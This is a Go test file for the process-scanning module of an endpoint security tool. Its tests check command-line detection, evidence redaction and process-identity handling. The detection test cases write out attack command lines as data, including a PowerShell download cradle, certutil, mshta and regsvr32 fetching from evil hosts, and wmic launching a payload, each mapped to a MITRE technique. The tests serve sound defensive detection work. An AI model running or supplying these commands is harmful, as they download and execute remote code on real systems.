package process

import (
	"context"
	"errors"
	"strings"
	"testing"
	"time"

	"github.com/rayk0l/corvus/internal/core"
)

type fakeProcessHandle struct {
	pid            int32
	name           string
	cmdline        string
	exe            string
	startMS        int64
	verifyStartMS  int64
	nameErr        error
	cmdlineErr     error
	exeErr         error
	startTimeErr   error
	verifyStartErr error
	cancel         context.CancelFunc
}

func (p fakeProcessHandle) PID() int32                           { return p.pid }
func (p fakeProcessHandle) Name(context.Context) (string, error) { return p.name, p.nameErr }
func (p fakeProcessHandle) Cmdline(context.Context) (string, error) {
	if p.cancel != nil {
		p.cancel()
	}
	return p.cmdline, p.cmdlineErr
}
func (p fakeProcessHandle) Exe(context.Context) (string, error) { return p.exe, p.exeErr }
func (p fakeProcessHandle) CreateTime(context.Context) (int64, error) {
	return p.startMS, p.startTimeErr
}
func (p fakeProcessHandle) VerifyCreateTime(context.Context) (int64, error) {
	if p.verifyStartMS == 0 && p.verifyStartErr == nil {
		return p.startMS, p.startTimeErr
	}
	return p.verifyStartMS, p.verifyStartErr
}

func processTestScanner(now time.Time, handles ...processHandle) *Scanner {
	return &Scanner{
		list: func(context.Context) ([]processHandle, error) { return handles, nil },
		now:  func() time.Time { return now },
	}
}

func TestBinKey(t *testing.T) {
	cases := map[string]string{
		"POWERSHELL.EXE": "powershell",
		"cmd.exe":        "cmd",
		" Wmic ":         "wmic",
		"chrome.exe":     "chrome",
	}
	for in, want := range cases {
		if got := binKey(in); got != want {
			t.Errorf("binKey(%q) = %q, want %q", in, got, want)
		}
	}
}

// Golden cases mirroring legacy-python/tests/test_process_cmdline.py intent.
func TestAnalyseCmdlineLOLBins(t *testing.T) {
	cases := []struct {
		bin      string
		cmdline  string
		exePath  string
		wantRisk core.RiskLevel
		wantMit  string
	}{
		{"powershell.exe", `powershell -enc SGVsbG8gd29ybGQ=`, "", core.RiskHigh, "T1059.001"},
		{"powershell.exe", `powershell -nop -w hidden -c IEX(New-Object Net.WebClient).downloadstring('http://x')`, "", core.RiskHigh, "T1059.001"},
		{"certutil.exe", `certutil -urlcache -f http://evil/x.exe x.exe`, "", core.RiskHigh, "T1105"},
		{"certutil.exe", `certutil -decode payload.b64 out.bin`, "", core.RiskHigh, "T1140"},
		{"mshta.exe", `mshta javascript:alert(1)`, "", core.RiskHigh, "T1218.005"},
		{"mshta.exe", `mshta http://evil.tld/a.hta`, "", core.RiskHigh, "T1218.005"},
		{"regsvr32.exe", `regsvr32 /s /n /u /i:http://evil/x.sct scrobj.dll`, "", core.RiskHigh, "T1218.010"},
		{"wmic.exe", `wmic process call create "cmd /c evil.exe"`, "", core.RiskHigh, "T1047"},
		{"rundll32.exe", `rundll32 javascript:\..\..\mshtml,RunHTMLApplication`, "", core.RiskHigh, "T1218.011"},
		{"cmd.exe", `cmd.exe /c powershell -enc AAAA`, "", core.RiskHigh, "T1059.003"},
	}
	for _, tc := range cases {
		got := analyseCmdline(tc.bin, tc.cmdline, tc.exePath)
		if len(got) == 0 {
			t.Errorf("%s: expected findings for %q, got none", tc.bin, tc.cmdline)
			continue
		}
		found := false
		for _, f := range got {
			if f.MitreID == tc.wantMit {
				found = true
				if f.Risk != tc.wantRisk {
					t.Errorf("%s: risk=%v want=%v (%s)", tc.bin, f.Risk, tc.wantRisk, f.Title)
				}
				break
			}
		}
		if !found {
			t.Errorf("%s: no finding with MITRE %s (got %d findings)", tc.bin, tc.wantMit, len(got))
		}
	}
}

func TestAnalyseCmdlineBenign(t *testing.T) {
	benign := [][]string{
		{"notepad.exe", `"C:\Windows\notepad.exe"`},
		{"powershell.exe", `powershell Get-Process`},
		{"cmd.exe", `cmd /c dir`},
		{"certutil.exe", `certutil -hashfile file.exe SHA256`},
	}
	for _, c := range benign {
		if got := analyseCmdline(c[0], c[1], ""); len(got) > 0 {
			t.Errorf("benign flagged: %s %s -> %v", c[0], c[1], got[0].Title)
		}
	}
}

func TestCommandLinePatternDoesNotProveExecutionOutcome(t *testing.T) {
	findings := analyseCmdline("certutil.exe", `certutil -urlcache -f https://example.test/a a`, "")
	if len(findings) != 1 || findings[0].EvidenceClass != core.EvidenceAnomaly {
		t.Fatalf("expected an observed syntax anomaly, got %+v", findings)
	}
	assessment := core.Assess([]core.Result{{Scanner: moduleName, Required: true,
		Status: core.StatusSuccess, Findings: findings}}, true, false)
	if assessment.Verdict != core.VerdictNoIndicators {
		t.Fatalf("command-line syntax alone changed verdict to %s", assessment.Verdict)
	}
}

func TestAnalyseCmdlineScopedSupportingSemantics(t *testing.T) {
	tests := []struct {
		name        string
		bin         string
		cmdline     string
		exePath     string
		wantKind    string
		wantWording string
	}{
		{
			name: "PowerShell NoProfile automation syntax",
			bin:  "powershell.exe", cmdline: `powershell.exe -NoProfile Get-Date`,
			wantKind: "process.powershell_no_profile", wantWording: "no-profile flag",
		},
		{
			name: "PowerShell network-capable method reference",
			bin:  "powershell.exe", cmdline: `powershell.exe Invoke-WebRequest -Uri https://intranet.example/package`,
			wantKind: "process.powershell_network_method", wantWording: "network-capable method name text",
		},
		{
			name: "PowerShell network-method superstring remains textual context",
			bin:  "powershell.exe", cmdline: `powershell.exe Write-Output 'DownloadFilename'`,
			wantKind: "process.powershell_network_method", wantWording: "network-capable method name text",
		},
		{
			name: "PowerShell ordinary Base64 decoding API",
			bin:  "powershell.exe", cmdline: `powershell.exe [Convert]::FromBase64String($configuration)`,
			wantKind: "process.powershell_frombase64string", wantWording: "frombase64string text",
		},
		{
			name: "PowerShell quoted FromBase64String remains textual context",
			bin:  "powershell.exe", cmdline: `powershell.exe Write-Output 'FromBase64String'`,
			wantKind: "process.powershell_frombase64string", wantWording: "frombase64string text",
		},
		{
			name: "BitsAdmin transfer configuration",
			bin:  "bitsadmin.exe", cmdline: `bitsadmin.exe /transfer deployment https://intranet.example/package C:\Deploy\package`,
			wantKind: "process.bitsadmin_transfer", wantWording: "/transfer option",
		},
		{
			name: "CMD text-processing pipeline",
			bin:  "cmd.exe", cmdline: `cmd.exe /c echo healthy | findstr healthy`,
			wantKind: "process.cmd_echo_pipe", wantWording: "echo pipeline syntax",
		},
		{
			name: "user-location Base64-like argument",
			bin:  "helper.exe", cmdline: `helper.exe --configuration ` + strings.Repeat("A", 104),
			exePath:  `C:\Users\alice\AppData\Local\Temp\helper.exe`,
			wantKind: "process.general_userland_base64like", wantWording: "base64-like text",
		},
		{
			name: "user-location hidden-window option",
			bin:  "updater.exe", cmdline: `updater.exe --hidden`,
			exePath:  `C:\Users\alice\AppData\Local\Temp\updater.exe`,
			wantKind: "process.general_userland_hidden", wantWording: "hidden-window option text",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := analyseCmdline(tt.bin, tt.cmdline, tt.exePath)
			if len(got) != 1 {
				t.Fatalf("analyseCmdline() emitted %d findings, want 1: %+v", len(got), got)
			}
			finding := got[0]
			if finding.Kind != tt.wantKind {
				t.Errorf("Kind = %q, want %q", finding.Kind, tt.wantKind)
			}
			if finding.EvidenceClass != core.EvidenceContext {
				t.Errorf("EvidenceClass = %q, want %q", finding.EvidenceClass, core.EvidenceContext)
			}
			if finding.Risk != core.RiskInfo {
				t.Errorf("Risk = %s, want %s", finding.Risk, core.RiskInfo)
			}
			if finding.Confidence != 80 {
				t.Errorf("Confidence = %d, want 80", finding.Confidence)
			}
			if finding.MitreID != "" {
				t.Errorf("MitreID = %q, want no unsupported technique mapping", finding.MitreID)
			}
			if _, present := finding.Details["pid_hint"]; present {
				t.Errorf("Details retained basename-only pid_hint: %+v", finding.Details)
			}
			if _, present := finding.Details["detection"]; present {
				t.Errorf("Details retained an abuse/suspiciousness label: %+v", finding.Details)
			}
			if finding.Details["cmdline"] != tt.cmdline {
				t.Errorf("cmdline detail changed before sensitive-evidence policy: %#v", finding.Details["cmdline"])
			}
			if finding.Remediation != "Review whether this command-line syntax is expected for the process." {
				t.Errorf("unexpected remediation for supporting observation: %q", finding.Remediation)
			}

			wording := strings.ToLower(finding.Title + "\n" + finding.Description)
			if !strings.Contains(wording, tt.wantWording) || !strings.Contains(wording, "observed command line") {
				t.Errorf("wording does not state the observed syntax: %q", wording)
			}
			for _, unsupported := range []string{"suspicious", "abuse", "malicious", "obfuscat", "payload", "downloaded", "fetched", "executed"} {
				if strings.Contains(wording, unsupported) {
					t.Errorf("wording %q contains unsupported term %q", wording, unsupported)
				}
			}

			assessment := core.Assess([]core.Result{{
				Scanner: moduleName, Required: true, Status: core.StatusSuccess, Findings: got,
			}}, true, false)
			if assessment.Verdict != core.VerdictNoIndicators {
				t.Errorf("supporting syntax observation changed assessment to %s", assessment.Verdict)
			}
		})
	}
}

func TestApplySensitiveEvidencePolicyRedactsCommandLine(t *testing.T) {
	const commandLine = `powershell.exe -NoProfile Get-Date`

	for _, tt := range []struct {
		name             string
		includeSensitive bool
		want             string
	}{
		{name: "redacted by default", want: "[redacted; rerun with --include-sensitive-evidence]"},
		{name: "included when requested", includeSensitive: true, want: commandLine},
	} {
		t.Run(tt.name, func(t *testing.T) {
			finding := core.Finding{Details: map[string]any{"cmdline": commandLine}}
			applySensitiveEvidencePolicy(&finding, tt.includeSensitive)
			if got := finding.Details["cmdline"]; got != tt.want {
				t.Fatalf("cmdline detail = %#v, want %q", got, tt.want)
			}
		})
	}
}

func TestGeneralUserlandURLDoesNotEmitFinding(t *testing.T) {
	got := analyseCmdline("updater.exe", `updater.exe --feed https://updates.example/feed`,
		`C:\Users\alice\AppData\Local\Temp\updater.exe`)
	if len(got) != 0 {
		t.Fatalf("user-location URL alone emitted findings: %+v", got)
	}
}

func TestGeneralSupportingPatternsRequireUserlandPath(t *testing.T) {
	for _, cmdline := range []string{
		`helper.exe --configuration ` + strings.Repeat("A", 104),
		`helper.exe --hidden`,
	} {
		if got := analyseCmdline("helper.exe", cmdline, `C:\Program Files\Helper\helper.exe`); len(got) != 0 {
			t.Errorf("non-userland process emitted general finding for %q: %+v", cmdline, got)
		}
	}
}

func TestScanPropagatesProcessIdentityAndNormalizesStartTime(t *testing.T) {
	observed := time.Date(2023, 11, 14, 22, 14, 20, 123000000, time.UTC)
	s := processTestScanner(observed, fakeProcessHandle{
		pid: 4242, name: "powershell.exe", cmdline: `powershell.exe -NoProfile Get-Date`,
		exe: `C:\Program Files\PowerShell\7\pwsh.exe`, startMS: 1700000000123,
	})
	findings, err := s.Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if err != nil || len(findings) != 1 {
		t.Fatalf("Scan() findings=%+v err=%v", findings, err)
	}
	f := findings[0]
	if f.ProcessID == nil || *f.ProcessID != 4242 {
		t.Fatalf("ProcessID = %v, want numeric PID 4242", f.ProcessID)
	}
	wantStart := time.Date(2023, 11, 14, 22, 13, 20, 123000000, time.UTC)
	if f.ProcessStartTime == nil || !f.ProcessStartTime.Equal(wantStart) {
		t.Errorf("ProcessStartTime = %v, want %s", f.ProcessStartTime, wantStart)
	}
	if f.ObservedAt == nil || !f.ObservedAt.Equal(observed) {
		t.Errorf("ObservedAt = %v, want %s", f.ObservedAt, observed)
	}
	if f.ProcessName != "powershell.exe" || f.ExecutablePath != `C:\Program Files\PowerShell\7\pwsh.exe` {
		t.Errorf("process identity = %q/%q", f.ProcessName, f.ExecutablePath)
	}
	if f.RawObservationID != "process:000001" {
		t.Errorf("RawObservationID = %q", f.RawObservationID)
	}
	if !f.DetectedAt.After(wantStart) || f.DetectedAt.Equal(observed) {
		t.Errorf("DetectedAt %s was conflated with process start or fixed observation time", f.DetectedAt)
	}
}

func TestScanPreservesDistinctProcessInstancesAndPIDReuse(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	handles := []processHandle{
		fakeProcessHandle{pid: 100, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`, exe: `C:\PowerShell\pwsh.exe`, startMS: 1700000000000},
		fakeProcessHandle{pid: 101, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`, exe: `C:\PowerShell\pwsh.exe`, startMS: 1700000001000},
		fakeProcessHandle{pid: 100, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`, exe: `C:\PowerShell\pwsh.exe`, startMS: 1700000002000},
	}
	findings, err := processTestScanner(observed, handles...).Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if err != nil || len(findings) != 3 {
		t.Fatalf("Scan() emitted %d findings, want 3 distinct instances; err=%v", len(findings), err)
	}
	seen := map[string]bool{}
	for _, f := range findings {
		if seen[f.RawObservationID] {
			t.Fatalf("duplicate raw observation ID %q", f.RawObservationID)
		}
		seen[f.RawObservationID] = true
	}
	if got := core.ProcessLinkageBetween(findings[0], findings[2]); got != core.ProcessNotLinked {
		t.Fatalf("same PID with different start times = %s, want NOT_LINKED", got)
	}
}

func TestScanMultipleRuleMatchesShareRawObservation(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	s := processTestScanner(observed, fakeProcessHandle{
		pid: 77, name: "powershell.exe", exe: `C:\PowerShell\pwsh.exe`, startMS: 1700000000000,
		cmdline: `powershell -NoProfile Invoke-WebRequest https://intranet.example/file`,
	})
	findings, err := s.Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if err != nil || len(findings) != 2 {
		t.Fatalf("Scan() emitted %d findings, want two semantic findings; err=%v", len(findings), err)
	}
	if findings[0].RawObservationID == "" || findings[0].RawObservationID != findings[1].RawObservationID {
		t.Fatalf("rule matches do not share raw observation identity: %+v", findings)
	}
	if !core.FindingsKnownDependent(findings[0], findings[1]) {
		t.Fatal("same process observation was treated as independent evidence")
	}
}

func TestScanMetadataFailuresDoNotFabricateIdentity(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	s := processTestScanner(observed,
		fakeProcessHandle{
			pid: 88, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`,
			startTimeErr: errors.New("access denied"), exeErr: errors.New("process exited"),
		},
		fakeProcessHandle{
			pid: 89, name: "powershell.exe", cmdlineErr: errors.New("access denied"),
			exe: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, startMS: 1700000000000,
		},
	)
	findings, err := s.Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if !errors.Is(err, core.ErrPartialCoverage) || len(findings) != 0 {
		t.Fatalf("Scan() findings=%+v err=%v", findings, err)
	}
}

func TestScanMinorMetadataGapIsAssessmentSufficient(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	handles := make([]processHandle, 20)
	for i := range handles {
		handles[i] = fakeProcessHandle{
			pid: int32(100 + i), name: "benign.exe", cmdline: "benign.exe",
			exe: `C:\Program Files\Benign\benign.exe`, startMS: 1700000000000 + int64(i),
		}
	}
	handles[0] = fakeProcessHandle{
		pid: 100, name: "benign.exe", cmdline: "benign.exe",
		exeErr: errors.New("process exited"), startMS: 1700000000000,
	}

	result := core.Run(context.Background(), processTestScanner(observed, handles...), &core.Config{})
	if result.Status != core.StatusPartial || !result.AssessmentCoverageSufficient {
		t.Fatalf("minor process metadata gap = %+v, want sufficient partial", result)
	}
}

func TestScanMinorStartTimeGapRetainsMinimumIdentity(t *testing.T) {
	observed := time.Date(2026, 9, 15, 12, 0, 0, 0, time.UTC)
	handles := make([]processHandle, 40)
	for i := range handles {
		handles[i] = fakeProcessHandle{
			pid: int32(200 + i), name: "benign.exe", cmdline: "benign.exe",
			exe: `C:\Program Files\Benign\benign.exe`, startMS: 1700000000000 + int64(i),
		}
	}
	handles[0] = fakeProcessHandle{
		pid: 200, name: "protected.exe", nameErr: nil,
		startTimeErr: errors.New("access denied"),
	}

	result := core.Run(context.Background(), processTestScanner(observed, handles...), &core.Config{})
	if result.Status != core.StatusPartial || !result.AssessmentCoverageSufficient {
		t.Fatalf("minor start-time gap = %+v, want sufficient partial with PID/name retained", result)
	}
}

func TestScanSubstantialMetadataGapLimitsAssessment(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	handles := make([]processHandle, 20)
	for i := range handles {
		handles[i] = fakeProcessHandle{
			pid: int32(100 + i), name: "benign.exe", cmdline: "benign.exe",
			exe: `C:\Program Files\Benign\benign.exe`, startMS: 1700000000000 + int64(i),
		}
	}
	for i := 0; i < 2; i++ {
		handles[i] = fakeProcessHandle{
			pid: int32(100 + i), name: "benign.exe", cmdline: "benign.exe",
			exeErr: errors.New("process exited"), startMS: 1700000000000 + int64(i),
		}
	}

	result := core.Run(context.Background(), processTestScanner(observed, handles...), &core.Config{})
	if result.Status != core.StatusPartial || result.AssessmentCoverageSufficient {
		t.Fatalf("substantial process metadata gap = %+v, want limiting partial", result)
	}
}

func TestScanSevenOf283MetadataGapIsVisibleAndAssessmentSufficient(t *testing.T) {
	observed := time.Date(2026, 9, 15, 12, 0, 0, 0, time.UTC)
	makeHandles := func(withThreatEvidence bool) []processHandle {
		handles := make([]processHandle, 283)
		for i := range handles {
			handles[i] = fakeProcessHandle{
				pid: int32(1000 + i), name: "benign.exe", cmdline: "benign.exe",
				exe: `C:\Program Files\Benign\benign.exe`, startMS: 1700000000000 + int64(i),
			}
		}
		for i := 0; i < 7; i++ {
			handles[i] = fakeProcessHandle{
				pid: int32(1000 + i), name: "protected.exe",
				startTimeErr: errors.New("access denied"),
			}
		}
		if withThreatEvidence {
			handles[7] = fakeProcessHandle{
				pid: 1007, name: "powershell.exe", cmdline: "powershell.exe -encodedcommand Zm9v",
				exe: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, startMS: 1700000000007,
			}
		}
		return handles
	}

	for _, tc := range []struct {
		name               string
		withThreatEvidence bool
		wantVerdict        core.Verdict
	}{
		{name: "benign bounded gap", wantVerdict: core.VerdictNoIndicators},
		{name: "syntax remains supporting", withThreatEvidence: true, wantVerdict: core.VerdictNoIndicators},
	} {
		t.Run(tc.name, func(t *testing.T) {
			result := core.Run(context.Background(), processTestScanner(observed, makeHandles(tc.withThreatEvidence)...), &core.Config{})
			result.Required = true
			if result.Status != core.StatusPartial || !result.AssessmentCoverageSufficient {
				t.Fatalf("7/283 process result = %+v", result)
			}
			if !strings.Contains(result.Error, "process metadata unavailable for 7 of 283 observations") {
				t.Fatalf("exact limitation missing: %q", result.Error)
			}
			assessment := core.Assess([]core.Result{result}, true, false)
			if assessment.Verdict != tc.wantVerdict || assessment.Complete {
				t.Fatalf("assessment = %+v, want verdict %s complete=false", assessment, tc.wantVerdict)
			}
		})
	}
}

func TestScanRejectsIdentityChangedDuringMetadataLookup(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	s := processTestScanner(observed, fakeProcessHandle{
		pid: 91, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`,
		startMS: 1700000000000, verifyStartMS: 1700000001000,
	})
	findings, err := s.Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if !errors.Is(err, core.ErrPartialCoverage) || len(findings) != 0 {
		t.Fatalf("Scan() findings=%+v err=%v", findings, err)
	}
}

func TestScanRejectsReplacementBeforeInitialStartRead(t *testing.T) {
	before := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	after := before.Add(2 * time.Second)
	clockCalls := 0
	s := processTestScanner(before, fakeProcessHandle{
		pid: 93, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`,
		startMS: before.Add(time.Second).UnixMilli(),
	})
	s.now = func() time.Time {
		clockCalls++
		if clockCalls == 1 {
			return before
		}
		return after
	}
	findings, err := s.Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if !errors.Is(err, core.ErrPartialCoverage) || len(findings) != 0 {
		t.Fatalf("post-enumeration replacement findings=%+v err=%v", findings, err)
	}
}

func TestScanSensitivePolicyPreservesIdentity(t *testing.T) {
	observed := time.Date(2026, 9, 8, 12, 0, 0, 0, time.UTC)
	handle := fakeProcessHandle{pid: 90, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`, exe: `C:\PowerShell\pwsh.exe`, startMS: 1700000000000}
	redacted, err := processTestScanner(observed, handle).Scan(context.Background(), &core.Config{})
	if err != nil {
		t.Fatal(err)
	}
	included, err := processTestScanner(observed, handle).Scan(context.Background(), &core.Config{IncludeSensitive: true})
	if err != nil {
		t.Fatal(err)
	}
	if len(redacted) != 1 || len(included) != 1 || redacted[0].Details["cmdline"] == included[0].Details["cmdline"] {
		t.Fatalf("sensitive evidence policy did not differ as expected: redacted=%+v included=%+v", redacted, included)
	}
	if redacted[0].RawObservationID != included[0].RawObservationID || core.ProcessLinkageBetween(redacted[0], included[0]) != core.ProcessLinked {
		t.Fatal("redaction changed non-sensitive process identity")
	}
}

func TestScanCancellationAndEnumerationFailure(t *testing.T) {
	cancelled, cancel := context.WithCancel(context.Background())
	cancel()
	findings, err := processTestScanner(time.Now().UTC(), fakeProcessHandle{pid: 1}).Scan(cancelled, &core.Config{})
	if !errors.Is(err, context.Canceled) || len(findings) != 0 {
		t.Fatalf("cancelled Scan() findings=%v err=%v", findings, err)
	}

	wantErr := errors.New("enumeration failed")
	s := &Scanner{list: func(context.Context) ([]processHandle, error) { return nil, wantErr }}
	if findings, err = s.Scan(context.Background(), &core.Config{}); !errors.Is(err, wantErr) || len(findings) != 0 {
		t.Fatalf("enumeration failure findings=%v err=%v", findings, err)
	}
}

func TestScanReturnsCancellationDuringMetadataLookup(t *testing.T) {
	ctx, cancel := context.WithCancel(context.Background())
	s := processTestScanner(time.Now().UTC(), fakeProcessHandle{
		pid: 92, name: "powershell.exe", cmdline: `powershell -NoProfile Get-Date`,
		startMS: 1700000000000, cancel: cancel,
	})
	findings, err := s.Scan(ctx, &core.Config{IncludeSensitive: true})
	if !errors.Is(err, context.Canceled) || len(findings) != 0 {
		t.Fatalf("mid-lookup cancellation findings=%+v err=%v", findings, err)
	}
}
